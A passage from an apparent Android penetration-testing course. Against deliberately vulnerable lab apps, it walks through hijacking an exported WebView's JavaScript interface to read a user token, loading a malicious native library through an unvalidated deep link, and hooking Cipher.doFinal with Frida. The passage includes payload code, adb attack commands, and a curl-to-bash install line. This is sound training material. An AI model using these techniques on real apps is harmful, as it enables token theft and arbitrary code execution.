If USB debugging is enabled, the app may detect it and display the message:

![Screen titled "Secret Lab" with a message: "Unauthorized: Android debugger (ADB) is enabled.](images/module-249-033.png)

To bypass this check, open the device's settings and navigate to `About emulated device`. Tap on Build number seven times until the message `You are now a developer!` appears. Then, go to `Settings → System → Developer options` and disable `USB debugging` under the Debugging section.

![Developer options screen with "Use developer options" enabled. Options for USB debugging, wireless debugging, ADB authorization timeout, bug report shortcut, and verbose vendor logging are all disabled.](images/module-249-032.png)

After disabling USB debugging, reopen both the `Waiting` and `EvilApp` applications. Within a few seconds, the secret token (flag) will be displayed on the screen of the `Waiting` app, confirming that the `PendingIntent` was successfully hijacked and executed.

![Screen titled "Secret Lab" displaying the text "HTB{3xpl0it1ng_P3nt1ng_1nt3nts}".](images/module-249-031.png)


# Exploiting WebViews
---

As discussed in the first module, a `WebView` is a component that allows Android apps to display web content as part of the application's layout. While this feature adds immense flexibility and functionality, it also opens up a spectrum of vulnerabilities that can expose the app to various web-based attacks if not implemented correctly. Although `WebViews` are often overlooked in security assessments, they hold significant potential for exploitation. Learning how to test WebViews for vulnerabilities not only strengthens your penetration testing abilities but also deepens your grasp of core security principles in Android development. In the following paragraphs, we will examine an application that uses a `WebView` to present the content of a news website.

---
## Injecting Javascript Code to Exploit WebViews

For this example, we will primarily use an Android Virtual Device (AVD), though the process is compatible with any other Android device, physical or emulated. Let's connect to the device via ADB and install the application.

```shell
adb connect
adb install myapp.apk

Performing Streamed Install
Success
```

Running the application, we see a menu with article categories.

![News Aggregator app screen with buttons for "Tech Trends," "Health Matters," "Global Politics," "Entertainment Buzz," and "Sports Update." Option to configure IP address.](images/module-249-036.png)

We can tap the `Configure IP Address` in the left corner to connect to the application's server and retrieve the articles. A pop-up window will allow us to fill in this information.

![News Aggregator app screen with fields to enter IP address "192.168.5.10" and port "5000." Options to "Cancel" or "OK." Buttons for "Tech Trends" and "Health Matters" below.](images/module-249-035.png)

Once the IP and PORT are set, we'll select a specific category of article to read. Tapping the `TECH TRENDS` button, the following article is displayed.

![News Aggregator app screen titled "Tech Trends" with a welcome message for John. Text discusses advancements in technology, AI, IoT, and blockchain.](images/module-249-034.png)

This is an article talking about technology trends. At the top right of the screen, we notice that we are logged in as the user `John`. Let's use JADX to examine the application's source code and look for potential vulnerabilities and misconfigurations.

```shell
jadx-gui myapp.apk
```

![Code editor showing Java code in MainActivity. It sets OnClickListener for buttons: "Tech Trends," "Health Matters," and "Global Politics." File structure on the left.](images/module-249-037.png)

In the snippet above, we observe that the button `R.id.btnTechTrends` triggers the method:

```java
m135lambda$onCreate$0$comhacktheboxmyappMainActivity(view);
```

Double-clicking it reveals the following:

![Code editor showing Java method in MainActivity. It creates an intent for WebViewActivity, adding a URL with IP address and port as extras. File structure on the left.](images/module-249-039.png)

This code creates an Intent to launch `WebViewActivity`. It appends a URL—constructed from the `ipAddress` and `port` fields—as extra data in the intent and starts the activity using `startActivity(intent)`. The URL points to the path `/userAuth` and uses the HTTP protocol. Examining the `WebViewActivity` class reveals the following:

![Code editor showing Java code in WebViewActivity. It sets up a WebView, enables JavaScript, and loads a URL from an intent extra. Includes NewsReaderInterface with a method to get a user token. File structure on the left.](images/module-249-038.png)

This snippet initializes a WebView and enables JavaScript using `.setJavaScriptEnabled(true)`. It then adds a JavaScript interface, exposing the native `NewsReaderInterface` class to JavaScript under the same name.

```java
this.webView.addJavascriptInterface(new NewsReaderInterface(), "NewsReaderInterface"); 
```

Enabling a JavaScript interface within a WebView introduces significant security concerns, as it creates a bridge between web content and the native Android code. Through this interface, malicious JavaScript can potentially interact with and exploit exposed application methods or data. After setting up the interface, the code retrieves the URL passed via the intent and loads it into the `WebView` using `this.webView.loadUrl(stringExtra);`. Visiting `http://192.168.5.10:5000/userAuth` in a browser and selecting "View Page Source" allows us to inspect the underlying HTML and JavaScript of the loaded page.


```html
<html>
    <head>
        <title>News Articles</title>
    </head>
    <body>
        <script>
            // Function to receive the user token from the Android side and redirect
            function receiveUserTokenAndRedirect(token) {
                // Check if the token is not null or empty
                if (token) {
                    // Redirect to the specified URL with the token as a parameter
                    //document.body.innerHTML = redirectUrl;
                    const redirectUrl = 'http://' + '192.168.5.10' + ':5000/article?token=' + token;
                    console.error(redirectUrl);
                    window.location.href = redirectUrl;
                } else {
                    console.error('User token is null or empty');
                }
            }

            // Call the getUserToken method from the Android side
            if (typeof NewsReaderInterface !== 'undefined' && NewsReaderInterface.getUserToken) {
                const userToken = NewsReaderInterface.getUserToken();
                // Call the receiveUserTokenAndRedirect function with the retrieved token
                receiveUserTokenAndRedirect(userToken);
            } else {
                console.error('getUserToken method not available');
            }
        </script>
    </body>
</html>
```

As we can see, this is the page that gets retrieved whenever the `TECH TRENDS` button is tapped. The page then redirects to `http://192.168.5.10:5000/article`, appending the value of the `token` variable as a URL parameter. This token is fetched from the application through the JavaScript `NewsReaderInterface` we previously identified. Since `WebViewActivity` is launched with a URL passed via Intent and exposes the user's token through a JavaScript interface, we can try to capture it by injecting a malicious script. The `AndroidManifest.xml` confirms that `WebViewActivity` is exported and accessible externally.

![AndroidManifest.xml file showing application settings and activities. ComingSoon is not exported, while WebViewActivity and MainActivity are exported. Includes intent filter for main launcher activity. File structure on the left.](images/module-249-040.png)

Because `WebViewActivity` is exported, it can be accessed by third-party apps or via Android Debug Bridge (ADB). To exploit this, we'll start by hosting a local server that serves our malicious JavaScript payload. Using ADB, we'll then launch `WebViewActivity` and supply our server's URL in place of the intended one. This causes the app to execute our injected JavaScript in its `WebView`, allowing us to extract the user's token. 

We'll begin by creating the payload. In a file named `payload.js`, add the following JavaScript code:


```javascript
const userToken = NewsReaderInterface.getUserToken();
document.body.innerHTML = 'Token: ' + userToken;
```

Next, create the `index.html` file that will invoke the above JavaScript code.

```html
<!DOCTYPE html>
<html>
<head>
    <title>Hello World</title>
    <style>
        body {
            background-color: #101622;
            color: #9fef00;
        }
    </style>
</head>
<body>
    <script src="payload.js"></script>
</body>
</html>
```

For the server, take the code below and save it to file named `server.js`.

```javascript
const http = require('http');
const fs = require('fs');
const localIPAddress = '0.0.0.0';
const port = 3000;

const server = http.createServer((req, res) => {
    if (req.url === '/') {
        // Serve the HTML file
        fs.readFile('index.html', (err, data) => {
            if (err) {
                res.writeHead(404);
                res.end("ERROR: File not found");
            } else {
                res.writeHead(200, { 'Content-Type': 'text/html' });
                res.end(data);
            }
        });
    } else if (req.url === '/payload.js') {
        fs.readFile('payload.js', (err, data) => {
            if (err) {
                res.writeHead(404);
                res.end("ERROR: File not found");
            } else {
                res.writeHead(200, { 'Content-Type': 'application/javascript' });
                res.end(data);
            }
        });
    } else {
        // Handle other requests
        res.writeHead(404);
        res.end("Not Found");
    }
});

server.listen(port, localIPAddress, () => {
    console.log(`Server running at http://${localIPAddress}:${port}/`);
});
```

This is our local server where the app will make the request. Finally, let's start our server using the following commands.

```shell
curl -fsSL https://deb.nodesource.com/setup_lts.x | sudo -E bash - && sudo apt-get install -y nodejs
node server.js

Server running at http://0.0.0.0:3000/
```

Before we use ADB to start the application, let's find the IP of our host machine.

```shell
ifconfig

en0: flags=8863<UP,BROADCAST,SMART,RUNNING,SIMPLEX,MULTICAST> mtu 1500
	options=6460<TSO4,TSO6,CHANNEL_IO,PARTIAL_CSUM,ZEROINVERT_CSUM>
	ether 92:23:27:bb:aa:3a
	inet6 fe80::1812:d38f:7435:e374%en0 prefixlen 64 secured scopeid 0xf 
	inet6 fd13:dead:beef:0:58:91d7:a225:7928 prefixlen 64 autoconf secured 
	inet 10.206.0.114 netmask 0xfffffc00 broadcast 10.206.3.255
	nd6 options=201<PERFORMNUD,DAD>
	media: autoselect
	status: active
```

In this example, interface `en0` has the local host IP address `10.206.0.114`, which the AVD can reach. Now that the server is running and we'e verified the IP, we can use ADB to directly launch the app's `WebViewActivity`.

```shell
adb shell am start -n com.hackthebox.myapp/.WebViewActivity -a android.intent.action.VIEW -e url "http://10.206.0.114:3000/"

Starting: Intent { act=android.intent.action.VIEW cmp=com.hackthebox.myapp/.WebViewActivity (has extras) }
```

The above command starts the `WebViewActivity` activity within the `com.hackthebox.myapp` application, and passes along the URL `http://10.206.0.114:3000/` as extra data. 

![News Aggregator app screen displaying a token: "HTB{b3J5eWVnQkZGTHVhbmdrQU5JbHpGSkR3i}".](images/module-249-041.png)

Our attack succeeded, as the token is now displayed inside the WebView.


# Insecure Library Load Through Deep Linking
---

Deep linking is a technique that allows apps to open specific pages or content directly. This means a user can click a link in an email, web page, or another app and be taken straight to a particular screen within the target app, bypassing the need to navigate from the homepage. While deep links greatly enhance user experience, they must be implemented securely to avoid introducing vulnerabilities. Poorly configured deep links can expose applications to various security risks, including unauthorized access to sensitive features or data. Attackers may exploit these flaws to conduct phishing attacks, access private information, or manipulate app behavior.

Securing deep link implementations requires validating input data, verifying the authenticity of the calling application, and enforcing proper access controls. For both penetration testers and developers, understanding how deep links function—and the security implications they carry—is essential for mitigating potential threats.

In the following example, we'll examine a banking application that uses deep links to provide direct access to a specific feature of the bank's website. We’ll use an Android Virtual Device (AVD) for demonstration, although the same process applies to any rooted or non-rooted Android device. Let's connect to the device via ADB and install the application.

```shell
adb connect
adb install myapp.apk

Performing Streamed Install
Success
```

After launching the app, we find that it's a banking application displaying the user's account overview.

![MyBank app screen showing account balance of $27,254. Buttons for "Transfer Money," "View Transactions," and "Banking Services." Recent activity includes deposits, grocery expenses, and ATM withdrawals. Option to configure IP address.](images/module-249-047.png)

Before we start enumerating the application, we need to configure the server's IP address and port so the app can communicate properly. Tap the `Configure IP Address` button in the top-left corner, enter the appropriate IP and port, and confirm by tapping `OK`.

![MyBank app screen with account balance of $27,254. IP address "192.168.1.16" and port "8000" fields for configuration. Options to "Cancel" or "OK."](images/module-249-046.png)

Exploring the corresponding website reveals the following section:

![Section titled "Making Internet A Brand New Experience" with placeholder text. Four cards: "Online Business," "Business Plan," "Mobile Bank," and "Online Deposit," each with brief descriptions and links to read more or update.](images/module-249-045.png)

This is the official website for the bank's application. Among its features is an "Update" link, which allows users to download updates. To interact with the site from the device, open the emulator's Chrome browser and navigate to the specified IP address and port.

![Cards for "Business Plan," "Mobile Bank," and "Online Deposit" with brief descriptions. Links to "Read More" or "Update."](images/module-249-044.png)

Once the pages loads, tap the `Update` link.

![All files access screen for MyBank app version 1.0. Option to allow access to manage all files is disabled. Information about file permissions and a prompt to enable access.](images/module-249-043.png)

This triggers an attempt to open the banking app via a deep link, but it requires user permission. Grant the permission when prompted, then tap the Update button again.

![MyBank app screen showing account balance of $27,254. Buttons for "Transfer Money," "View Transactions," and "Banking Services." Recent activity includes deposits, grocery expenses, and ATM withdrawals. Notification: "Updates downloaded. Please restart the app and enjoy."](images/module-249-042.png)

This time, the update process completes successfully, and the app displays the message: `Updates downloaded. Please restart the app and enjoy.`

Restart the app by issuing the following command:

```shell
adb shell am force-stop com.hackthebox.myapp
```

Now, reopen the application by tapping its icon.

![MyBank app screen showing account balance $27,254 with options to transfer money, view transactions, and access banking services.](images/module-249-049.png)

The update was successful—the app has now upgraded from `v1.0` to `v2.0`. 

Next, let's inspect the underlying mechanism by viewing the website's source code. Right-click the page and choose `View Page Source` to reveal the following code snippet.

![HTML code snippet for Mobile Bank feature with update link.](images/module-249-048.png)

We can see the deep link used in the update process: `app://myapp?url=http://192.168.5.9/libupdate.so`. Let's break down its structure.

| **Component**                                            | **Description**                                                                                                     |
| -------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------- |
| `Scheme (app://)`                                        | A custom scheme used to trigger the app rather than open a webpage. This is defined by the app's developers.        |
| `Host (myapp)`                                           | Identifies which app should handle the deep link. In this case, the `myapp` host is used by the banking app.        |
| `Query Parameter (?url=http://192.168.5.9/libupdate.so)` | Specifies the actual resource to retrieve—in this case, a `.so` shared library file hosted at `http://192.168.5.9`. |

When the update link is tapped within the device, this deep link starts the application and passes the url parameter (`http://192.168.5.9/libupdate.so`) to it. To confirm how the app handles this parameter, let's examine the `AndroidManifest.xml` using JADX.

```shell
jadx-gui myapp.apk
```

![File explorer showing Android project files with AndroidManifest.xml open, displaying app configuration and activities.](images/module-249-051.png)

The manifest snippet above provides key insights:

| **Attribute** | **Description** |
|---------------|-----------------|
| `android:exported="true"` | Specifies that the `UpdateActivity` is accessible to external applications. |
| `<category android:name="android.intent.category.BROWSABLE"/>` | Declares that the activity can be triggered by web content, such as clicking a link in a browser—essential for enabling deep linking. |
| `<data android:scheme="app" android:host="myapp"/>` | Defines the URI structure that this activity responds to. In this case, any intent matching `app://myapp` will be routed to `UpdateActivity`, enabling deep link functionality. |

Another important detail is the attribute `android:name="com.hackthebox.myapp.CheckForUpdates"` within the `<application>` tag. This line tells us that the class `CheckForUpdates` extends the `Application` class. In Android, the `Application` class serves as the entry point for maintaining global application state and is instantiated before any activities or services. It's commonly used for setting up shared resources or initializing libraries that need to be available app-wide. As a result, any code inside `CheckForUpdates` runs automatically before any other component of the app.

Taking this into account, it's likely that `UpdateActivity` is responsible for handling the deep link we saw earlier: `app://myapp?url=http://192.168.5.9/libupdate.so`. 

![File explorer showing Kotlin source code for UpdateActivity class, extending AppCompatActivity with onCreate method.](images/module-249-050.png)

The above snippet reveals the line:

```java
this.url = getIntent().getData().getQueryParameter("url");
```

This line of code extracts the `url` parameter from the deep link and stores it in the `url` variable. So, when the link `app://myapp?url=http://192.168.5.9/libupdate.so` is triggered, the string `http://192.168.5.9/libupdate.so` gets passed to `UpdateActivity`. After extracting the URL, the method `requestPermission()` is called.

![File explorer showing Kotlin code for UpdateActivity with requestPermission method handling file access and errors.](images/module-249-052.png)

If the user grants permission, the `downloadFile(this.url, this.saveDir);` method will be called. 

Looking at the top of the class `UpdateActivity` in the previous image, we notice the line:

```java
String saveDir = String.valueOf(Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS));
```

This determines the path to the public downloads directory on the external storage and converts it to a String, which is then stored in the variable `saveDir`. It's reasonable to conclude that the file downloaded from the URL `http://192.168.5.9/libupdate.so` gets saved to the device's external storage—more specifically, in the directory `/sdcard/Download/`. 

Next, we turn to the `CheckForUpdates` class to see how the application handles update verification. One of the first methods invoked is `checkForUpdates()`, which we'll analyze next.

![File explorer showing Kotlin code for CheckForUpdates class with onCreate, checkForUpdates, and setInitialVersion methods.](images/module-249-053.png)

Reading the content of this method reveals the line:

```java
String update = new Update().update(String.valueOf(Environment.getExternalStorageDirectory()), getFilesDir().getAbsolutePath(), this);
```

This line invokes the `update()` method of the `Update` class, passing in three parameters:

| **Parameter** | **Description** |
|---------------|-----------------|
| `String.valueOf(Environment.getExternalStorageDirectory())` | This returns the root path of the external storage (`/sdcard`), which is generally accessible to the user and other apps. This directory is likely where the updated library file is downloaded. |
| `getFilesDir().getAbsolutePath()` | This points to the app's internal storage directory (`/data/data/com.hackthebox.myapp/files`), where private app files are stored. It’s probably used as the destination where the update should be applied or loaded from. |
| `this` | Refers to the current Activit;’s context, which is often necessary for accessing resources, application preferences, or performing operations that require a context object. |

The method then evaluates the return value of `update()`. If the returned string is not equal to `"v1.0"`, it updates the value of the `version` key in the `app_properties` Shared Preferences file. The new version string is likely the result returned from the `update()` method, indicating that a newer version is now active. Double-clicking on the `ClientCookie.VERSION_ATTR` reference confirms that the preference key being modified is `"version"`.

![File explorer showing Kotlin interface ClientCookie with static string attributes for cookie properties.](images/module-249-055.png)

The `CheckForUpdates` class also contains a method named `setInitialVersion()`, which sets an initial value for the `version` key and stores a token retrieved via the `b55n21()` method into the same `SharedPreferences` file.

Next, we inspect the `Update` class to understand how the update mechanism works.

![File explorer showing Kotlin code for Update class with update method handling file streams and JNI string retrieval.](images/module-249-054.png)

Breaking the code snippet down, the line:

```java
public native String stringFromJNI(Context context);
```

declares a native method, which likely interacts with the native library `libupdate.so`. When called, this method returns a string—probably the version number retrieved from the shared object. 

The subsequent code moves the downloaded `libupdate.so` file from the external storage directory `/sdcard/Download/` into the app's internal file directory `/data/data/com.hackthebox.myapp/files/`. After the move, the line:

```java
System.load(filesDir + "/updates.so");
```

loads the native library into memory, making its native methods (like `stringFromJNI`) available for use within the app.

Finally, `stringFromJNI(context)` is called, and its return value is sent back as the result of the `update()` method.

---

Checking the `MainActivity`, we see that the method `setVersionText()` retrieves the `version` value from the `app_properties` Shared Preferences file and displays it on the screen. This confirms that the update process directly affects what is shown to the user by updating the stored version string.

![File explorer showing Kotlin code for MainActivity class with onCreate, setColors, and setVersionText methods.](images/module-249-057.png)

Allowing the application to handle a deep link that downloads and loads a shared library can lead to serious security issues. An analysis of the app's source code reveals no input validation or other safeguards in place. This means an attacker could craft a cmalicious shared library, deliver it via a deep link, and have the application download and load it—ultimately executing arbitrary native code.

The `setInitialVersion()` method in the `CheckForUpdates` class also shows that the app stores a token value in the `app_properties` Shared Preferences file. To exploit this behavior, we can create a custom shared library designed to extract that token. We'll start by creating a new project in Android Studio. Choose `New Project` → `Native C++`, name the app `MyApp`, and set the package name to `com.hackthebox.myapp`.

![New Project setup screen in Android Studio for a Native C++ app, showing project name, package, save location, language, minimum SDK, and build configuration.](images/module-249-056.png)

After creating the project, right-click the package name under `app` → `java` → `com.hackthebox.myapp`, then select `New` → `Java Class`. Name it `Update` and paste the following code:

```java
package com.hackthebox.myapp;

import android.app.Application;
import android.content.Context;

public class Update extends Application {

    static {
        System.loadLibrary("update");
    }

    String token = stringFromJNI(this);

    String stringFromJNI(Context context) {
        return null;
    }
}
```

This Java class mirrors the Update class from the original application and will interact with the malicious native code defined in the C++ file we'll create next. It ensures the app builds successfully and allows us to extract the shared library without compilation errors.

Next, create a C++ source file. Right-click on `app` → `cpp`, select `New` → `C/C++ Source File`, name it `update-lib`, and insert the following code:

```c++
#include <jni.h>
#include <string>
#include <android/log.h>

extern "C" JNIEXPORT jstring JNICALL
Java_com_hackthebox_myapp_Update_stringFromJNI(JNIEnv* env, jobject thiz, jobject context) {
    jclass contextClass = env->GetObjectClass(context);
    jmethodID getSharedPreferencesMethod = env->GetMethodID(contextClass, "getSharedPreferences", "(Ljava/lang/String;I)Landroid/content/SharedPreferences;");
    jstring prefName = env->NewStringUTF("app_properties");
    jobject sharedPreferences = env->CallObjectMethod(context, getSharedPreferencesMethod, prefName, 0);

    jclass sharedPreferencesClass = env->GetObjectClass(sharedPreferences);
    jmethodID getStringMethod = env->GetMethodID(sharedPreferencesClass, "getString", "(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;");
    jstring key = env->NewStringUTF("token");
    jstring defaultValue = env->NewStringUTF("");
    jstring value = (jstring) env->CallObjectMethod(sharedPreferences, getStringMethod, key, defaultValue);

    const char *valueStr = env->GetStringUTFChars(value, NULL);
    env->ReleaseStringUTFChars(value, valueStr);

    return env->NewStringUTF(valueStr);
}
```

The native method must be named `Java_com_hackthebox_myapp_Update_stringFromJNI` because it follows the JNI (Java Native Interface) naming convention, which includes the full package and class name (`com.hackthebox.myapp.Update`) and the method being invoked (`stringFromJNI`). Additionally, the method must accept a third parameter—`context`—which represents the calling class's context. This is essential for accessing Android-specific components, such as Shared Preferences.

Within the method, a reference to the Shared Preferences object named `app_properties` is created, and the value associated with the key `token` is retrieved. This value is then returned to the `Update` Java class, which, in turn, returns it to the `CheckForUpdates` class via the statement:

```java
return stringFromJNI(context);
```

The `CheckForUpdates` class stores this return value in the Shared Preferences file under the key `version`. Since the `MainActivity` reads the `version` preference and displays its value through the `setVersionText()` method, the user's token is ultimately printed on the screen in place of the version number.

Before building the application, we need to configure the `CMakeLists.txt` file located under `app` -> `cpp`. In Android projects, `CMakeLists.txt` is used by CMake to define how native C/C++ code should be compiled into shared libraries. It specifies details such as source files, target names, dependencies, and build options. When a library is defined in this file, its name is automatically prefixed with `lib` and suffixed with `.so`. For example, if you define a library named `update`, the resulting file will be named `libupdate.so`.

Since the original application's native library is called `libupdate.so`, we must include the line `add_library(update SHARED update-lib.cpp)` at the end of the `CMakeLists.txt` file. The final configuration should look like this:

```cmake
cmake_minimum_required(VERSION 3.22.1)

project("myapp")

add_library(${CMAKE_PROJECT_NAME} SHARED
        native-lib.cpp)

target_link_libraries(${CMAKE_PROJECT_NAME}
        android
        log)

add_library(update SHARED
        update-lib.cpp)
```

Finally, click the `Build` tab at the top of Android Studio and select `Clean Project`. Once the cleanup is complete, either return to the `Build` tab and choose `Rebuild Project`, or use the terminal to build the project with `CMake`. To do this manually, navigate to the directory containing the `CMakeCache.txt` file and run the following command:

```shell
cd app/.cxx/Debug/241o2f2p/arm64-v8a/ && cmake --build . --target update
```

You should see output in the `Build` tab at the bottom of the window similar to the following:

![Android Studio Build Output showing successful build of MyApp with 46 tasks executed in 6 seconds.](images/module-249-058.png)

Once the build completes successfully, the generated library `libupdate.so` will be located in the project’s build directory. Copy it into your working directory with the following command (adjust the path if your Android Studio projects are stored elsewhere):

```shell
cp ~/AndroidStudioProjects/MyApp/app/build/intermediates/cxx/Debug/241o2f2p/obj/arm64-v8a/libupdate.so .
```

Now, start a local HTTP server using Python to host the malicious shared library:

```shell
python3 -m http.server 8000                                                                    11s

Serving HTTP on :: port 8000 (http://[::]:8000/) ...
```

With the server running, use ADB to send a deep link that triggers the app to download the malicious library:

```shell
adb shell am start -W -a android.intent.action.VIEW -d "app://myapp?url=http://192.168.5.8:8000/libupdate.so"

Starting: Intent { act=android.intent.action.VIEW dat=app://myapp/... }
Status: ok
LaunchState: WARM
Activity: com.hackthebox.myapp/.UpdateActivity
TotalTime: 436
WaitTime: 472
Complete
```

Make sure to replace `192.168.5.8` with your actual local IP address. The above command starts an activity on the device that can handle the `VIEW` action for the specified URI `app://myapp?url=http://192.168.5.8:8000/libupdate.so`, which in this case is `UpdateActivity`. Once executed, the app downloads the malicious library, displays the message `Updates downloaded. Please restart the app and enjoy.`, and logs the download event on your Python server.

```bash
Serving HTTP on :: port 8000 (http://[::]:8000/) ...
::ffff:192.168.5.7 - - [16/Feb/2024 17:09:11] "GET /libupdate.so HTTP/1.1" 200 -
```

Finally, restart the application to load the malicious library and display the stolen data in the field where the version number is normally shown.


```shell
adb shell am force-stop com.hackthebox.myapp
```

![MyBank app screen showing account balance $27,254, options to transfer money, view transactions, banking services, and recent activity list.](images/module-249-059.png)

The `token` is successfully retrieved and printed on the screen.


# Hooking Java Methods
---

In Android application penetration testing, understanding how apps behave at runtime is essential. This is where dynamic analysis becomes particularly valuable, offering insights that static analysis may overlook. One of the most powerful techniques in dynamic analysis (and the focus of this section) is `Dynamic Code Instrumentation`. 

Unlike static analysis, dynamic instrumentation enables us to observe, trace, and modify an application's behavior during execution without altering its original source code. This technique is invaluable for bringing hidden issues and vulnerabilities to the surface, understanding complex behavior, and ultimately assessing the security of an application under real-world conditions.

#### Applications of Code Instrumentation

|**Application**|**Description**|
|-|-|
| `Performance Analysis` | Instrumentation allows developers to measure the execution time of different parts of the code, identify bottlenecks, and optimize performance. |
| `Debugging` | By inserting logging statements or breakpoints, developers can trace the execution flow and isolate bugs. |
| `Behavioral Analysis` | Observing how an application reacts to various inputs provides insights into functionality and areas for improvement. |
| `Security Analysis` | In penetration testing, instrumentation reveals how an app interacts with user data and uncovers vulnerabilities that attackers can exploit. |

In the following section, we will demonstrate a technique for capturing the return value of a Java method using a tool called Frida—a dynamic instrumentation toolkit widely used by developers, reverse engineers, and security researchers. It enables the injection of JavaScript or native code directly into the memory of running Android processes.

`Method hooking`, a core technique in dynamic analysis, allows testers to intercept method calls to observe inputs and outputs, alter return values, or change parameters. In this section, we will focus specifically on intercepting and logging a method's return value.

This example will primarily use an Android Virtual Device (AVD), although the process is compatible with any physical or emulated Android device. Let’s begin by connecting to the device via ADB and installing the application.

```shell
adb connect
adb install myapp.apk

Performing Streamed Install
Success
```

Running the application, we see that it is an online shopping app that allows users to browse and purchase products.

![Supermarket app screen showing balance $35, item list with prices, discount code field, basket with 3 items, and buy button.](images/module-249-060.png)

In the top-right corner of the screen, there is a `Discount code` field where users can enter a promotional code to receive a discount. Let's open the application using JADX to examine its source code.

```shell
jadx-gui supermarket.apk
```

![File explorer showing Java code for MainActivity in example.supermarket package with onTextChanged method handling text changes and encryption.](images/module-249-061.png)

The source code reveals that class and method names have been obfuscated. However, upon analyzing the `onTextChanged()` method within the app's MainActivity, we can deduce that it listens for input changes in a particular field and stores the input string in the variable `obj`.

```java
String obj = MainActivity.this.f2075q.getText().toString();
```

The code then performs a decryption operation using keys and algorithms sourced from native code. It compares the user's input to the result of this decryption: 

```java
if (!obj.equals(new String(cipher.doFinal(Base64.decode(stringFromJNI, 0)), "utf-8")))
```

Given that the discount code field is the only visible input on the app's screen, this code likely handles that feature. To investigate further, we'll use Frida to hook into the method that processes the comparison—specifically the return value of `cipher.doFinal()`, which likely contains the correct discount code. Before proceeding with our script, let's briefly review how Frida interacts with Java code.

#### 1. Injecting Code into Running Processes

Frida allows for the injection of arbitrary code into active processes. On Android and other Linux-based systems, this is typically done using `ptrace`, though equivalent mechanisms exist on other platforms. Once injected, Frida operates within the target application's runtime, enabling custom scripts to execute alongside the app's native code.

#### 2. Bridging Different Runtime Environments

Frida acts as a bridge between its embedded JavaScript engine ([Duktape](https://duktape.org/) or [V8](https://v8.dev/)) and the target application's [Java Virtual Machine (JVM)](https://www.ibm.com/docs/en/b2b-integrator/6.1.1?topic=management-java-virtual-machine). This bridge allows JavaScript code to perform meaningful actions within the app's Java environment, such as invoking methods, accessing fields, and modifying class behavior at runtime.

#### 3. Manipulating Java Objects and Classes

Frida uses a technique known as method hooking, which intercepts calls to specific methods of Java classes. When a method is hooked, Frida redirects the call to a handler function defined in JavaScript. There, we can inspect or modify the arguments, execute the original method, or alter the return value. This capability is crucial for dynamic analysis, enabling real-time inspection and modification of the application's behavior.

#### 4. Runtime Type Information

`Runtime Type Information` is a technology that allows applications (and, by extension, tools like Frida) to dynamically query and interact with objects, regardless of their compile-time types. This is crucial for Frida's operation, as it needs to inspect, modify, and interact with various objects and classes at runtime. Frida leverages [Runtime Type Information (RTTI)](https://en.wikipedia.org/wiki/Run-time_type_information), available within the JVM, to interact with Java objects and perform the previously mentioned operations.

---

## Building the Script

Now that we have an understanding of how Frida uses JavaScript to hook into method calls, the next step is to gather the information needed to hook the `Cipher.doFinal()` method. Specifically, we need to identify the method;s argument types and the full package name of the `Cipher` class. A quick search for `Cipher.doFinal() android` provides the following as the first result.

![Google search results for 'Cipher.doFinal() android' showing a link to Android developer documentation on Cipher.](images/module-249-064.png)

This is Android's official documentation for the Class `Cipher`. Right at the top of the screen, we notice the class's package name is `javax.crypto.Cipher`.

![Android Developers documentation page for the Cipher class, showing class hierarchy and a summary of constants and methods.](images/module-249-063.png)

As we continue to read through the documentation, we come to the section [Public Methods](https://developer.android.com/reference/javax/crypto/Cipher#public-methods_1). It includes the method signatures available within the `Cipher` class, showcasing the diversity of overloads for handling different operations. Looking at the table on the right-side of the page, we can see seven different methods with the name `doFinal()`.

![Documentation for doFinal method in Cipher class, explaining encryption/decryption process, parameters, and return value.](images/module-249-062.png)

We already know that the specific `doFinal()` method used in the app takes only one argument, which suggests it is the `public final byte[] doFinal(byte[] input)` variant. To write an effective Frida script, it's essential to identify both the method's signature (including the number and type of parameters) and the class that implements it. In this case, the method accepts a single parameter of type `byte[]`.

With both the method signature and the class's package name confirmed, we can now write our hook. Create a file named `snippet.js` and add the following JavaScript code:

```js
// Initiates a Frida script to interact with Java classes and methods.
Java.perform(function () {
    // Accesses the Cipher class from the Java Cryptography API.
    var Cipher = Java.use('javax.crypto.Cipher');

    // Hooks into the doFinal method of the Cipher class that processes a byte array.
    Cipher.doFinal.overload('[B').implementation = function (input) {
        // Executes the original doFinal method with the given input and stores the result.
        var result = this.doFinal(input);

        // Creates a new String object from the result byte array assuming it's UTF-8 encoded.
        var decryptedString = Java.use("java.lang.String").$new(result, "UTF-8");
        
        // Logs the decrypted string to the console.
        console.log("Decrypted string: " + decryptedString);

        // Returns the decryption result to ensure the app's functionality remains unaffected.
        return result;
    };
});
```

Let's analyze the the script.

|**Instruction**|**Description**|
|-|-|
| `Java.perform(function () {...})` | The `Java.perform` is a Frida function that ensures the enclosed code is executed within the Java Virtual Machine (JVM). This is necessary for interacting with Java classes and methods in the targeted application. |
| `var Cipher = Java.use('javax.crypto.Cipher')` | The `Java.use` function is part of Frida's Java API, allowing the script to interact with Java classes. This line creates a reference to the `javax.crypto.Cipher` class from the Java Cryptography API that provides functionality for encryption and decryption operations.  |
| `Cipher.doFinal.overload('[B').implementation = function (input) {...}` | This line of code hooks into the `doFinal` method of the `Cipher` class, specifically targeting the overload that takes a byte array (`[B]`) as input. The `overload` function specifies which version of the method to hook based on its parameters, and the `implementation` instruction is used to define a new implementation for the hooked method. |
| `var result = this.doFinal(input)` | Inside the custom implementation, the snippet first calls the original `doFinal` method with the provided input (the encrypted data) to perform decryption. The result of this operation, which is a decrypted byte array, is stored in the variable `result`. |
| `var decryptedString = Java.use("java.lang.String").$new(result, "UTF-8")` | After the decryption, the script creates a new `String` object from the decrypted byte array, assuming the data is encoded in UTF-8. This step converts the binary data into a format readable for logging. |
| `console.log("Decrypted string: " + decryptedString)` | The decrypted string is logged and printed to the console. |
| `return result` | Finally, the script returns the original decryption result so that the app's functionality is not disrupted by the Frida script. This allows it to continue working with the decrypted data as if the hook was not in place. |

Once the script is created, we can move on to setting up Frida. As a client-server tool, Frida requires the server to be installed on the device and the client to be installed on our host machine. Attention should be given to installing the same version on both sides, or there will be difficulties with running the snippets. Start by downloading the correct version from the official [GitHub project](https://github.com/frida/frida/releases).

```shell
wget https://github.com/frida/frida/releases/download/16.1.11/frida-server-16.1.11-android-arm64.xz

<SNIP>
frida-server-16.1.11-android-ar 100%[====================================================>]  14,85M  1,66MB/s    in 17s     
